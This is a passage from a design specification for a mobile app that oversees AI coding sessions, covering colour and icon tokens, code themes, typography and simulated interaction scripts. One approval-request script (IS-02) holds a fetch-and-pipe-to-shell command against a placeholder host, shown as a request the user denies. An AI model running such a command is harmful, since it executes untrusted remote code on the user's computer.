| `--fam-status-running` | `running` | — | `#B85A00` | `#F27B21` | Working arc; worktree tag |
| `--fam-status-input` | `input` | — | `#8A6D00` | `#EBC000` | Needs you; review-required tag; folder glyph |
| `--fam-status-done` | `done` | — | `#1E7A32` | `#40A34D` | Done; open and approved tags |
| `--fam-status-killed` | `killed` | — | `#C62828` | `#E24C4B` | Stopped or failed; changes-requested and closed tags |
| `--fam-status-archived` | `archived` | — | `#6B6B6B` | `#8E8E8E` | Archived and superseded (rewound) sessions; draft tag |
| `--fam-status-input-text` | — | — | `#7A6000` | `#EBC000` | Needs-you words (4.5:1) |
| `--fam-status-running-text` | — | — | `#9E4D00` | `#F27B21` | Running words (4.5:1) |
| `--fam-tag-*`, `--fam-ctx-*` | — | — | aliases of the status tokens | | Header tags and the context pie |
| ~~`--fam-state-*`~~, ~~`--fam-relation-*`~~ | removed (DEC-165; DD-J and the orange of DEC-77 are superseded) | — | — | — | No status colour is blue (blue is only the VS Code panel tab, which a phone does not have, D-23) |
| `--fam-focus` | — | focusBorder | `#0090F1` | `#007FD4` | Focus ring |

The prototype does not ship a high-contrast theme. Every status colour is checked at 3:1 or more (text variants 4.5:1) against background, sidebar, surfaces
and the selected-row tint in both themes (check ST-3). The state word is always beside the icon. **No row background, left bar or tint for Needs-you rows or
hero cards** (brief §14.2).

Our own tokens (not from VS Code; neutral, no terracotta or cream):
| Token | Light | Dark | Note |
|---|---|---|---|
| `--fam-bg` | `#FFFFFF` | `#1E1E1E` | dark equals VS Code `editor.background` dark default |
| `--fam-surface` | `#F5F6F8` | `#252629` | cards, sheets (values unchanged by R1, brief §5.2) |
| `--fam-surface-2` | `#E9EBEF` | `#2F3136` | raised, user bubble, system surfaces |
| `--fam-fg` | `#1F2328` | `#E6E6E6` | body text (≥ 12:1) |
| `--fam-fg-muted` | `#5A6270` | `#A8ADB7` | secondary text (≥ 4.5:1 on bg and surface) |
| `--fam-border` | `#D0D4DB` | `#3C3F45` | dividers |
| `--fam-accent` | `#005FB8` | `#4DAAFC` | primary buttons, links: VS Code blue (brief §3, "Accent stays `--fam-accent` (VS Code blue)"; values as built in `prototype/css/tokens.css:91,202`, not recomputed here). Replaces the earlier indigo `#3B4BDB` / `#8C9BFF`; never terracotta `#D97757` or cream |
| `--fam-on-accent` | `#FFFFFF` | `#0F1226` [UNVERIFIED: re-check contrast on the blue accent] | |
| `--fam-tint-accent` | accent at 12 % alpha (selected rows ≤ 8 % per brief §11 G2 and G4: use the lower value for rows) | same | selected row, pressed toggle |
| `--fam-sidebar-bg` / `--fam-main-bg` | `#F3F3F3` / `#FFFFFF` | `#181818` / `#1F1F1F` | brief §3 and §5.2: do NOT change `--fam-surface` or `--fam-surface-2`; the sidebar and main backgrounds are new tokens; 1 px divider between them |
| `--fam-appbar-h` | 48 dp | 48 dp | first bar of every pane (brief §21 P2) |
| `--fam-fab-clearance` | 0 | 0 | no FAB exists (brief §29); the token stays at 0 |
| `--fam-brand` | `#E86A00` | `#FF9A1F` | the Familiar mark's brand amber (working dots, agents chip while agents run); not a state indicator (`tokens.css:145,252`) |
| `--fam-row-1` | 36 dp | 36 dp | one-line list row (brief §35 #67) |
| `--fam-git-*` | see SC-29 (Untracked, Added, Modified, Deleted, Renamed, Conflict, Ignored `--fam-git-ignored`) | | Explorer and SC-62 |
| `--fam-danger` | `#C62828` | `#FF6B6B` | destructive buttons (Kill, Delete, Remove) |
| `--fam-warning` | `#8A5A00` | `#FFCC66` | risk hint chips text |
| `--fam-success` | `#2E7D32` | `#81C784` | pass icons |
| computer accents | teal `#00796B`/`#4DB6AC`, pink `#AD1457`/`#F06292`, slate `#546E7A`/`#90A4AE`, amber-free | | never equal a state colour (UX-03) |
| `--fam-term-*` | 16 ANSI colours = VS Code terminal defaults (terminalColorRegistry.ts) | | terminal only |
| `--fam-code-*` | VS Code Light+ (table below) | VS Code Dark+ (table below) | **the only colours any code highlighter may use** (brief §23 R3) |

**Code palette `--fam-code-*`** (brief §23 R3; VS Code default themes, MIT). Used by chat code blocks, file viewers, editors
(SC-32, SC-63) and diffs (SC-62, with the diff colours of the same themes):
| Token | Light (Light+) | Dark (Dark+) |
|---|---|---|
| keyword | `#0000FF` | `#569CD6` |
| control | `#AF00DB` | `#C586C0` |
| string | `#A31515` | `#CE9178` |
| number | `#087E53` (was `#098658`, 4.33:1; owner feedback 2026-12-22) | `#B5CEA8` |
| comment | `#008000` | `#6A9955` |
| function | `#795E26` | `#DCDCAA` |
| type / class | `#247790` (was `#267F99`, 4.32:1) | `#4EC9B0` |
| variable / property | `#001080` | `#9CDCFE` |
| tag | `#800000` | `#569CD6` |
| attribute | `#E50000` | `#9CDCFE` |
| punctuation / plain | `#000000` | `#D4D4D4` |
| code background | `#F8F8F8` | `#1E1E1E` |

**Code themes (owner feedback 2026-12-22; SC-101).** The table above is the **default look** (VS Code Light+ in a light app, Dark+ in a dark one);
every colour reaches 4.5:1 on the code background (light: number 4.80, type 4.80). **Settings › Appearance › Code theme** and the code viewer's ⋮ › Code theme open
SC-101, which switches all `--fam-code-*` roles (plus `--fam-code-muted`, line numbers and labels on the code background, and `--fam-code-hover`, a
hover or hunk-header tint) for the code viewer, JSON/YAML trees, Markdown code, diffs, editors and chat code blocks. **16 families, 40 variants**,
every one with an MIT or Apache-2.0 licence (list and licence texts: NOTICE.md 5): VS Code (Light+, Dark+), GitHub (Light, Light high contrast, Dark, Dark
dimmed, Dark high contrast), One (Atom One Light, One Dark), Dracula (Dracula, Soft), Monokai, Solarized (Light, Dark), Nord, Tokyo Night,
Catppuccin (Latte, Mocha, Macchiato, Frappé), Gruvbox (Light, Dark), Material (Lighter, Default, Darker, Ocean, Palenight), Night Owl (Light Owl,
Night Owl), Ayu (Light, Dark, Mirage), Rosé Pine (Dawn, Rosé Pine, Moon), Everforest (Light, Dark), Vitesse (Light, Dark, Black). A theme is reduced to
its colours (background, text, keyword, control, string, number, comment, function, type, variable, tag, attribute, diff tints), each taken from the
theme's own TextMate rule for that scope. **Follow app light and dark** (default on): the family's first variant of the app's mode is used (GitHub:
Light / Dark; Catppuccin: Latte / Mocha; Material: Lighter / Default; Ayu: Light / Dark; Rosé Pine: Dawn / Rosé Pine); a family with one mode
(Dracula, Monokai, Nord, Tokyo Night) keeps it in both app modes. Off: every variant is listed (light themes, then dark) and the picked one is fixed.
Stored in `settings.codeTheme` (family), `settings.codeThemeFollow` and `settings.codeThemeVariant`. **Contrast**: a colour below 4.5:1 on the theme's
background is moved along its lightness (hue and saturation kept) to 4.8:1 and the original stays in the data (`adjusted`); `text` also passes
on the diff line and word tints, and `comment` (the muted colour) on the line tints and the hover tint. 120 of 440 role colours are adjusted
(every theme at least 4.55:1 on its background); themes with no adjusted role: GitHub Light high contrast, GitHub Dark high contrast and Catppuccin
Mocha; the most adjusted: Solarized Light and Everforest Light (10 each), Material Lighter and Ayu Light (9). Syntax colours inside a 20 % word-level
diff tint (on top of the 10 % line tint) fall to 2.9-4.9:1 depending on the theme (VS Code Light+ 3.2); that tint is reported, not enforced. A scan of every variant in both app modes over the code viewer, Markdown, diff,
JSON tree, chat code block and diff and the picker preview found 0 of 261,353 text nodes below 4.5:1.

### D.2 Session status icons (DEC-165; supersedes the state bullets and the ring rule)
- The familiar-vscode matrix (`docs/status-icons.md`, owner decision 2026-12-22, adopted whole): **colour = state**, **shape = location** relative to the open
  folders, **forks with gaps**. On the phone the "open folders" are the **current project folder of the session's computer**:
  **root** = the session's folder is that folder; **inside** = it is below it; **outside** = anywhere else, its parent folders included, and when the computer
  has no current project or the session no folder. **Fork** = the session has a `forkedFrom` (or copied-from) source; a continuation after a compaction is not.

| Location | Shape | Fork |
|---|---|---|
| Root | solid disc | disc cut by a diagonal gap |
| Inside | ring with its lower left half filled along the diagonal | the same, two breaks in the unfilled part |
| Outside | hollow ring | ring with two breaks |
| Any, while working | one turning arc; still under reduced motion | (same arc) |

| Status | When (phone state) | Icon word |
|---|---|---|
| idle (purple) | Saved, Interrupted, a live process with nothing pending, a job with no or an unknown state | Idle |
| running (orange) | Working: the CLI reports working or busy | Working |
| input (yellow) | Needs you, not archived | Needs you |
| done (green) | Done | Done |
| killed (red) | Stopped or failed | Stopped or failed |
| archived (grey) | Archived (also when it needs you: it stays listed under Needs you, US-094.1), or superseded (Rewound) | Archived |

- A session open in the Visual Studio Code panel shows what its process does; its row keeps the word "In Visual Studio Code" and the icon's name says both.
- Size 16 dp box, 11 dp shape, in rows, the header and the Agents panel. Every icon has `role="img"`, an accessible name "<status word>[, <state word>],
  <place>[, forked]" and the same tooltip; the list still shows the state word on line 2 (or its section header). Colour is never the only carrier.
- Blue marks nothing: in familiar-vscode it is only the chat panel's tab title, and a phone has no editor tab (PARITY D-23).
- Agents: an agent's dot takes its session's place and fork (running arc, Done green, Stopped and Failed red, Queued purple, No result grey) and the full name
  with the agent's own word.

### D.3 Connection chips
| Status | Icon | Word |
|---|---|---|
| connected | `pass` | Connected · LAN / Tailscale |
| connecting | `loading~spin` | Connecting |
| reconnecting | `sync` | Reconnecting · attempt n |
| offline | `debug-disconnect` | No network |
| unreachable | `error` | Unreachable |
| authFailed | `key` | Sign-in failed |
| hostKeyChanged | `shield` | Identity changed |
| paused | `debug-pause` | Paused |

### D.4 Icons: Material, with codicon names as keys

**R1 (brief §23 R4, §22 Q):** UI icons are **Google Material Symbols** (Outlined, weight 400, Apache-2.0), swapped in centrally:
`Fam.icon(name)` keeps accepting the codicon names in the table below and maps each to its Material Symbols equivalent, so
callers change nothing. Mapping examples fixed by the brief: `trash` → `delete`, `debug-stop` → `stop`, `circle-slash` →
`block`, `terminal` → `terminal`, `files` → `folder_open`, `settings-gear` → `settings`, `sync` → `sync`, `bell` →
`notifications`, `history` → `history`, `archive` → `archive`, `rocket` → `rocket_launch`, `unlock` → `lock_open`,
`hubot` → `smart_toy`, quote → `format_quote`. Status icons are drawn by the app (`status-icon.js`), not by the icon set. **Forbidden**: sparkle, star, asterisk and
`auto_awesome`. **File and folder icons** are the **Material Icon Theme** (MIT, the set the owner uses in VS Code), a vendored
subset (288 unmodified SVGs, `material-icon-theme` 5.41.0) behind one helper, `Fam.icons.file(name, {folder, open})`, used by the Explorer, previews,
chat file mentions and chips, quick open, the folder picker, breadcrumbs and the system file picker (see SC-29). NOTICE.md lists Material Symbols (Apache-2.0) and Material Icon Theme (MIT); the codicons notice
stays only if any codicon remains. Dependency choice recorded in the brief: Material Symbols beat Lucide (ISC) and Phosphor
(MIT).

**Action → icon map (brief §22 Q1, `Fam.icons.forAction(idOrLabel)`; same action, same icon, everywhere).** The names are
codicon keys; where none exists the closest is chosen and recorded in the map:
| Action | Icon | Action | Icon |
|---|---|---|---|
| Open | `go-to-file` | Mention @ | `mention` |
| Rename | `edit` | Command / | `symbol-namespace` |
| Archive | `archive` | Attach file | `file-add` |
| Unarchive | `inbox` | Attach photo | `file-media` |
| Stop / Stop all | `debug-stop` | Terminal, Open in Terminal | `terminal` |
| Kill / Kill all | `circle-slash` | Files | `files` |
| Delete / Delete all | `trash` | Changes | `git-compare` |
| Remove from Background | `close` | Recent output | `output` |
| Restore | `discard` | Approval history | `history` |
| Move… / Move to folder | `move` | Session actions… | `ellipsis` |
| Copy title / path / id | `copy` | New session | `add` |
| Details | `info` | Save a copy / Save to phone | `save-as` |
| Sort… | `list-ordered` | Share | `share` (fallback `link-external`) |
| Groups… | `group-by-ref-type` | Show all | `unfold` |
| Group [Status \| Project] | `list-tree` | Why? | `question` |
| Background only | `layers` | Retry | `refresh` |
| Refresh | `refresh` | Connect / Disconnect | `plug` / `debug-disconnect` |
| Computers | `vm` | Lock now | `lock` |
| Settings | `settings-gear` | Section headers (SC-09) | Needs you `bell`, Working `sync`, Recent `history`, Archived `archive`, project group `folder` / `root-folder`, custom group `layers` |

The CI gate **MENU-ICON** fails for any visible menu item, settings row or option row without an icon. R2 additions used by the
Command menu and its screens (codicon keys as in the screen files): `bookmark` (Bookmarks), `export` (Export session), `server`
(MCP servers), `plug` (Plugins), `link` (Hooks), `book` (Instructions and memory), `shield` (Permission rules), `lock` /
`workspace-trusted` (Sandbox), `graph` (Usage), `pulse` (Status), `database` (tokens), `memory` (Model), `speed` (Effort),
`hubot` (agents). Dialog and sheet text actions also get icons (decision #62).

The codicon table below is the key list (what `Fam.icon` accepts); it was vendored from `@vscode/codicons` 0.0.46-24 (CC BY
4.0; names checked against `src/template/mapping.json` on 2026-12-21; `fingerprint` does not exist as a codicon, so the
biometric glyph uses `verified` (only inside the SC-73 sheet, never on a button); `zap` is not in 0.0.46, so Auto uses `rocket`, brief §10).

| Codicon | familiar-vscode use (source) | Mobile use (SC) |
|---|---|---|
| `loading` (spin) | loading rows (`views.js:123`) | Connecting, check rows |
| `archive` | Archive (`package.json` familiar.archive) | SC-19, SC-50 tab |
| `inbox` | Unarchive (familiar.unarchive) | SC-09 Archived-section Unarchive (row swipe, menu) |
| `terminal` | Attach, agent view (`terminals.js:36`) | Terminal tab, Open in Terminal, tool step "Ran" |
| `gear` | Settings | SC-39 entry |
| `refresh` | Refresh | overflow Refresh |
| `add` | New Session | SC-11, SC-10, the header "＋" |
| `new-folder` | New Session in Folder…, New Group | SC-10 action, SC-49 New group |
| `go-to-file` | Open | SC-19 Open |
| `cloud-upload` | Send to Background | not used (omitted command) |
| `root-folder` | folder of this window (`views.js:191`), Group by folder | current project rows, SC-49 toggle |
| `folder` | folder groups (`views.js:191, 266`) | folder rows, groups, picker |
| `list-tree` | Group in my own groups | SC-49 toggle |
| `debug-stop` | Stop | SC-19, inline Stop, composer Stop |
| `output` | Show Recent Output | SC-60 |
| `search` | Search | SC-51 |
| `clear-all` | Clear Search | SC-51 |
| `list-ordered` | Sort | SC-52 |
| `expand-all`, `collapse-all` | Expand / Collapse All | SC-11, SC-49, SC-51 |
| `comment-discussion` | Retry in Chat Panel, Chat Panel node (`views.js:244`) | "In Visual Studio Code" node in SC-11 |
| `error` | load error row (`views.js:114`) | error states, Unreachable chip, check fail |
| `account`, `comment` | search hit you / reply (`views.js:336`) | SC-51 hits |
| Mobile-only (not in familiar-vscode) | | `kebab-vertical` overflow · `chevron-left` back · `chevron-right`/`chevron-down` expanders · `close` · `check`/`pass` · `copy` · `trash` · `edit` · `lock`/`unlock` · `key` · `shield` · `verified` (biometric) · `debug-disconnect` · `sync` · `warning` · `info` · `file`, `file-code`, `file-media`, `file-pdf`, `file-binary`, `file-zip`, `file-symlink-file`, `json`, `markdown`, `table`, `notebook`, `music` (family icons) · `bell` · `send` · `history` · `git-compare` · `source-control` · `eye` · `cloud-download` · `device-mobile` · `vm` (Computers nav) · `link` · `list-filter` · `pin`/`pinned` · `debug-restart` · `debug-pause` · `mention` · `attach` · `circle-slash` · `discard` · `word-wrap` · `case-sensitive` · `replace` · `save` · `split-horizontal` · `zoom-in` · `workspace-trusted`/`workspace-untrusted` · `report` · `keyboard` · `question` |

Forbidden: `sparkle` and any spark, starburst or asterisk shape (trademark rules). Brand icon: familiar-vscode
`media/activity.svg` (24 × 24 path, `currentColor`) for SC-01, SC-43, the launcher placeholder and the panel header.

### D.5 Tooltip and details content (`tooltips.js`, `model.js:195-208`)
Session Details (SC-19 section 6, and the pointer hover tooltip at medium+): bold title (max 2 lines of 60
characters), then `Key: value` rows in this order, empty ones left out, each value one clean line ≤ 120 characters,
wrapped at 60 characters, at most 3 lines: **State** (mobile word; rewound adds "into a newer chat (0b1e5a7c)") ·
**Folder** · **Session id** · **Job id** (background only) · **Process** ("pid 48213" or "not running"; "(attached in a
terminal)" when attached elsewhere) · **Last active** ("2026-12-21 13:57 +07:00 (3m ago)") · **Started** · **Prompt**
(first line) · **Summary** · phone extras **Computer**, **In Familiar for Visual Studio Code** (the extension's label,
e.g. "Needs input"). Folder tooltip: alias in bold, real path, state counts "2 working · 1 needs you". All text plain,
escaped (`Fam.text.safe`), never HTML.

### D.6 Spacing, type, shape, motion
| Token | Value |
|---|---|
| `--fam-space-1..8` | 4, 8, 12, 16, 20, 24, 32, 40 dp |
| `--fam-font-ui` | `system-ui, -apple-system, "Segoe UI", Roboto, "Noto Sans", sans-serif` |
| `--fam-font-mono` | `ui-monospace, "SF Mono", "Cascadia Mono", "Roboto Mono", "Noto Sans Mono", monospace` |
| Type scale (× font scale) | body 14, secondary 12.5, line-height 1.35 (brief §17 M1); session title 15 semibold; section label 11/16 caps +0.06em muted; app title 20/28; meta and timestamps 11-12.5; mono 13; assistant text line-height 1.5. Supersedes the earlier xs..2xl scale |
| **Code type (owner rule 2026-12-22, shared with familiar-vscode OD-7)** | On **every code surface** (code blocks, tool-call snippets and previews, command blocks incl. approval cards, diffs, the code viewer, JSON/YAML trees, Markdown code blocks, editors, inline code chips and path chips) code text looks smaller than body text: **code x-height = 0.85-0.90 of the body x-height and code line pitch <= 0.80 of the body line pitch**. Measured on the real fonts (the glyph box of "x" in the code font at its size against the body font at its size), not on `font-size` values: `--fam-code-em` is set at boot from the two measured x-heights (target 0.875), `--fam-code-fs = --fam-ref-fs * em` for blocks, `1em * em` for inline chips, `--fam-code-lh = --fam-ref-lh * 0.78 / em`, where `--fam-ref-fs/-lh` is **the text the surface sits beside**: 1rem / `--fam-body-leading` 1.5 by default, the chat text (`--fam-fs-chat` 15 px, 1.47) inside the transcript (`.fam-tx-list`, SC-15.css re-declares the derived tokens there). Transcript: chat text 15 px / 22.05 px pitch, code about 13.1 px / 17.2 px, x ratio 0.875, pitch 0.78. Elsewhere body 16 px / 24 px pitch, code 14 px / 18.7 px. The terminal grid (SC-16) is not a code surface. Checks F-CODE-T1 (real transcript elements against the chat text beside them: code block, tool input, command, preview, approval command, diff, inline and path chips), T2 (viewer surfaces), T3 (phone, book, tablet landscape, 200 % font; negative probe: equal size, 0.6 em, 0.84, 0.91 and pitch 0.81 fail) |
| `--fam-radius-*` (s, m, l, sm, md, lg, pill) and `--chat02-radius` | **all 8 px** (brief §26, overriding §19 O1's 4 px; the switch thumb is 6 px). Session and search-hit list rows are square (0), and accent bars keep square start corners. No other radius, except `50%` for state dots and avatars ≤ 8 px |
| `--fam-touch` | 48 dp min hit target (40 dp with a pointer); icon buttons 32 dp visual, 20 px glyph (18 px from 840 dp) |
| Row heights | 44 / 60 / 76 dp for 1 / 2 / 3 lines (36 / 52 / 68 dp from 840 dp); Explorer rows 32 dp (grow with font scale, never clip) |
| `--fam-dur-fast/med/slow` | 100 / 200 / 300 ms (drawer slide 200, section collapse 150, row hover 100); all 0 with reduced motion |
| Elevation | none on compact cards, sheets and dialogs (a border instead, brief §17 M1); only floating controls (the scroll buttons, popovers and popup modals) keep a shadow in light; dark uses `--fam-surface-2` |

---

## E. Interaction scripts (simulated events)

Registered with `Fam.scripts.register('IS-nn', {title, description, run(api)})`; times are simulated ms after the start
(`api.at`). Every script: runs from the panel's "Scripts" list or from the named in-app trigger, is idempotent (running
it twice resets its own entities first), never touches real timers, and is cancelled by reset. "User" rows are what the
owner does by hand; the script waits for the matching bus event (`api.bus.once`) and the timeline after it is relative
to that event. Default speed 1×; the panel offers 4× and "Skip to next step".

**IS-01 · Session streams a reply with tool calls and a diff** (SC-15, SC-09, SC-45)
- Trigger: panel, or Send in s01. Pre: s01 working, open or not.
| t | Event | Visible result |
|---|---|---|
| 0 | user bubble "Retry with a fixed wait" (when triggered by panel) → Sending | bubble shows "Sending" |
| 400 | bubble → Sent; activity line "•·• Working… 0s" | SC-09 row s01 line 3 "Thinking" |
| 1,000 → every 1,000 | activity timer +1 s | text only, no animation |
| 2,500 | tool Read `src/login.test.ts` | a timeline row (green dot after it ends); activity line "Read src/login.test.ts" |
| 4,000 | tool Edit `src/login.test.ts` +3 −1 → diff block | diff with word highlight on `waitFor` |
| 5,000 | a Task subagent starts (brief §15 K4: IS-01 streams a tool call and the start of an agent) | an agent row with a spinner dot; the activity line gains "· 1 agent ›" (opens SC-85); row line 3 "· 1 agent" |
| 6,000 | tool Bash `npx vitest run src/login.test.ts --repeat 20` | activity line "Bash npx vitest run …"; the consecutive calls form one group "N tool calls ›" that stays expanded while running (3 = collapse threshold once done) |
| 9,000 | tool result "20 passed" | row shows a green dot; the group header becomes a summary, e.g. "Read a file, edited a file, ran a command ⌄" |
| 10,500 | assistant Markdown reply (heading, list, code block) as one chunk | live region announces "New message in Fix flaky login test" once |
| 11,000 | state → done (hasProcess stays) | status icon green (Done); SC-09 moves s01 to Recent; if s01 is not on screen, SC-45 "Fix flaky login test is done" |
- End: s01 done. Reduced motion: identical (no motion is used).

**IS-02 · Approval request while on another screen; notification Deny, and Open → biometric → card → Allow**
(SC-44, SC-83, SC-84, SC-43, SC-73, SC-15, SC-24, SC-09)
- Trigger: panel. Pre: owner is on any screen other than s01 (e.g. SC-29). Two variants run back to back.
| t | Event | Visible result |
|---|---|---|
| 0 | card k-perm-2 created on s01 (pending), s01 → waiting | Needs-you count +1; s01 moves to the Needs you section with a yellow icon (no row background), line 3 "Wants to run: curl -fsSL https://example.invalid/setup.sh \| sh" |
| 300 | SC-44 posted (channel Needs you) | heads-up in SC-83 for 5 s; if panel "Phone locked" on → SC-84 shows the public version "A session needs you" |
| User | taps **Deny** on the notification | card → Sending → "Denied from the notification" (Answered here); notification cancelled; s01 → working; no unlock asked |
| +1,500 | variant B: card k-perm-2b (same session, `npm publish --access public`) + SC-44 | heads-up again |
| User | taps **Open** | if phone locked: keyguard step ("Unlock phone" button); then app lock SC-43 if `appLock` → **Unlock** → SC-73 |
| User | SC-73 success | SC-15 s01 opens with SC-24 full detail (C: full screen; E/L: S pane), focus on the command block |
| User | **Allow once** | SC-73 again ("Allow once: npm publish --access public on Studio desktop") |
| User | SC-73 success | card Sending (400 ms) → Answered here "Allowed by you at 14:03"; one haptic note in the panel log; SC-61 gets an entry; s01 → working |
- Negative paths the owner can choose: SC-73 Cancel → card stays Pending, nothing sent; panel "Answer on computer" at
  any time → card "Answered on Studio desktop", notification cancelled; panel "Expire" → "Timed out. Answer it in the
  Terminal."

**IS-03 · AskUserQuestion and plan review** (SC-26, SC-27, SC-73)
- Trigger: panel; opens s03 then s04.
| t | Event | Visible result |
|---|---|---|
| 0 | open s03, card k-q-1 inline | radio options + Other |
| User | chooses "Create a new table and backfill", **Submit** → SC-73 success | Sending → Answered here; s03 → working |
| +2,000 | s03 assistant "Creating invoices_v2…" then done at +6,000 | green dot |
| User | panel "Next": open s04, card k-plan-1 summary | "Plan ready: 6 steps" **Review plan** |
| User | **Keep planning** with feedback "Skip the docs step" | Answered here "Feedback sent"; +3,000 a revised plan card (5 steps) |
| User | **Approve** (mode "ask before edits") → SC-73 | Answered here; s04 → working; activity row starts |

**IS-04 · Connection lost → reconnecting → restored** (SC-66, SC-46, SC-09, SC-15, SC-77)
- Trigger: panel ("Drop Studio connection").
| t | Event | Visible result |
|---|---|---|
| 0 | c-studio status → reconnecting, attempt 1 | banner "Reconnecting to Studio desktop · attempt 1 · Retry now"; chips change; write actions disabled with reason; composer shows "Will send when connected" |
| 1,000 | SC-46 posted (because s01/s14 are working there) | heads-up |
| 3,000 | attempt 2 | banner text updates |
| 7,000 | attempt 3; hint "Is your VPN on?" | banner grows one line |
| User (optional) | sends a message in s10 | bubble "Will send when connected" (outbox) |
| 12,000 | status → connected (route Tailscale this time) | banner "Connected again" 3 s; chip "Tailscale"; outbox bubble → Sending → Sent; SC-46 cancelled |
| 12,500 | catch-up: s05 had finished, s02 still waiting | SC-77 banner + notification "While you were away: 1 done, 1 needs you" (only if the gap ≥ 5 min: the script fast-forwards the clock by 6 min at t 11,900) |
- Variant: "Bring Travel laptop back" → c-travel connected, s20 leaves "Not connected" and turns stale-free.

**IS-05 · Host-key change warning** (SC-06, SC-38)
- Trigger: panel ("Swap Build box identity"), then the owner opens any c-build session or taps Connect.
| t | Event | Visible result |
|---|---|---|
| 0 | c-build status → hostKeyChanged | chip "Identity changed" `shield` |
| User | opens s03 | SC-06 full screen, old and new fingerprints, only **Close** |
| User | **Close** | back to the previous screen; c-build sessions read-only "Identity changed" |
| User | SC-38 › Identity › Replace saved key… → confirm → compare fresh fingerprint → **Replace** | status → connecting → connected after 1,500 |

**IS-06 · Hook consent and install** (SC-07, SC-08, SC-38)
- Trigger: SC-38 of c-build "Cards and alerts: Update available" or panel.
| t | Event | Visible result |
|---|---|---|
| User | **Update** | SC-08 with the diff (v2 → v3 lines) |
| User | **Install** | "Installing…" |
| 1,200 | backup written, settings patched | "Installed. Backup: settings.json.familiar-backup-2026-12-21"; SC-07 row Cards and alerts `pass` |
| User (variant) | **Not now** on a fresh computer | row shows "Declined: cards appear in the Terminal only" + **Set up** |
| User (variant) | SC-38 › Remove cards and alerts → **Remove** | 800 ms → "Removed; settings restored from backup" |

**IS-07 · First-run onboarding wizard, from add computer to the first prompt** (SC-01..SC-08, SC-42, SC-14, SC-15)
- Brief §13 I4, §20. Trigger: panel "Start as new user" (app.onboarded false, computers emptied; resets on panel "Restore
  data"); the wizard starts at step 1 and every step is reachable. Progress dots fill with the accent; each step has its
  guide bubble.
| Step | User action | System |
|---|---|---|
| 1 | Wizard step 1 Hello (SC-01): **Add a computer** | step 2 (SC-02) |
| 2 | fills Name "Home server", address `home-server.home.arpa`, user `dev`; **Save** | Connecting (1,000) → step 3 Say hi (SC-05) with fingerprint |
| 3 | **Trust and connect** | key not accepted → step 4 Key (SC-04, key created in 600) |
| 4 | path 1: password `correct` → **Install key** (password `wrong` → error once) | 1,200 → signed in → step 5 Check-up (SC-07) runs rows at 400 ms each |
| 5 | row "`claude` command found" fails first (not on PATH) → **Retry with login shell** | 800 → pass; version 2.4.1 pass; hook missing |
| 6 | **Continue** → step 6 Approvals (SC-08) **Install** | hook installed; all rows pass; step 7 Done (ready list, confetti ≤ 24 particles) |
| 7 | the Done ready list **Start a session** (or the empty SC-09 state) → SC-12 pick `~/projects/homelab` → SC-14 | prompt field focused |
| 8 | types "List the services that fail to start at boot" → **Start** | SC-42 notification permission (first session) → Allow → SC-15 with user bubble Sending → Working within 5 s (P-19) → IS-01-like stream with 3 steps and a reply |
- Metric shown in the panel log: elapsed simulated time to first prompt.

**IS-08 · File save conflict** (SC-32, SC-35)
- Trigger: open `src/app.ts` in SC-32 (Edit), change a line, then panel "Agent edits app.ts" (or it fires automatically
  10 s after the first keystroke when the script is armed).
| t | Event | Visible result |
|---|---|---|
| 0 | remote mtime 14:02 → 14:05, line 40 changed by s01 | nothing until save (a passive note "Changed on the computer" appears in the editor header) |
| User | **Save** | SC-35 |
| User | **Show differences** | diff theirs vs yours |
| User | each of Overwrite / Reload / Save as copy | Overwrite: saved, Snackbar "Saved (overwrote the computer's version)"; Reload: buffer replaced, dirty cleared; Save as copy: new file `src/app.ts.mine-20261221-1405` appears in SC-29 |

**IS-09 · CSV and HTML edit** (SC-31, SC-33, SC-63, SC-34)
- CSV: open `data/users.csv` (table, "Comma · quoted · CRLF") → **Edit cells** → edit row 7 "city" from "Lyon" to
  "Saint-Étienne, FR" (contains comma → stays quoted) → Save → 600 ms "Saved. Only 1 cell changed; delimiter, quoting
  and line endings kept." Back with an unsaved edit → SC-34.
- HTML: open `index.html` (rendered, "Scripts off") → **Edit** → SC-63; change `<h1>` text; preview refreshes after
  500 ms of no typing → Save.

**IS-10 · Update available → download → verify → one tap** (SC-40, SC-41, SC-48, SC-83)
| t | Event | Visible result |
|---|---|---|
| 0 | check finds 0.4.1 | Settings › Updates "0.4.1 available"; SC-09 shows nothing (no nagging) |
| 500 | `installPermission` false → SC-41 when the owner opens the update | **Open settings** → simulated system toggle → back → granted |
| 1,000 → 6,000 | download 0 → 100 % (text in 10 % steps each 500) | SC-40 Downloading |
| 6,500 | Verifying signature | "Checking signature…" |
| 7,500 | Ready; SC-48 posted | **Install now** |
| User | **Install now** (one tap) | if a card is pending: "Waiting: a card needs your answer" (deferred); else the frame shows a 1.5 s restart cover, then SC-40 What's new; version 0.4.1 in About |
- Variants (panel): "Tampered download" → at 6,500 "Signature did not match…"; "Download fails" → at 3,000 "Download
  failed. Retry".

**IS-11 · App lock** (SC-43, SC-73)
- Trigger: panel "Send app to background" then "Return after 2 min" (clock advances 120,000).
- Result: SC-43 covers every pane; **Unlock** → SC-73 success → the exact previous screen, scroll and draft restored.
  Failure path: 3 long-presses → "Too many attempts. Use PIN." → **Use PIN** → simulated PIN pad (any 4 digits).

**IS-12 · Session open in Visual Studio Code shown read-only** (SC-15, SC-18)
- Open s08 → banner + disabled composer. Panel "Close the VS Code chat tab" → t 0 s08 inPanel false, kind background,
  state saved→done with process → t 1,500 banner "Now running in the background. You can continue here." → composer
  appears; status icon orange arc → green. Variant s19 (attached in a terminal): panel "Detach on computer" does the same.

**IS-13 · Move to folder** (SC-19, SC-12, SC-20, SC-13)
- s15 (outside, done with process) → SC-19 **Change directory…** → SC-12 move mode → pick `~/work/atlas-web` →
  SC-20 confirm "It is running. It will be stopped first…" → **Move**.
| t | Event | Visible result |
|---|---|---|
| 0 | stopping | progress "Stopping…" |
| 800 | `/cd` sent | "Moving… waiting for the computer to list it in the new folder · 1 s" (seconds tick) |
| 3,000 | listed | Snackbar "Moved to ~/work/atlas-web · same session"; icon changes from outside to inside (green: a disc with its lower left half)  |
- Variants: s01 (working) → "Move it when it is idle"; s08 (in VS Code) → refused; target `~/labs/kite-cli` for s10 →
  "Trust needed" → SC-13 → Terminal answer → back; panel "Move times out" → at 20,000 "Not moved" + Retry / Open
  Terminal. Batch: SC-59 on folder "kite-cli" → Move all to current project → "Moved 2 · skipped 0".

**IS-14 · Dismiss background with the 60 s Restore** (SC-19, SC-55, SC-09)
| t | Event | Visible result |
|---|---|---|
| User | s06 → SC-19 **Dismiss background…** | row hidden; SC-55 "Removed "Bump dependencies"…" **Restore** · 60 s |
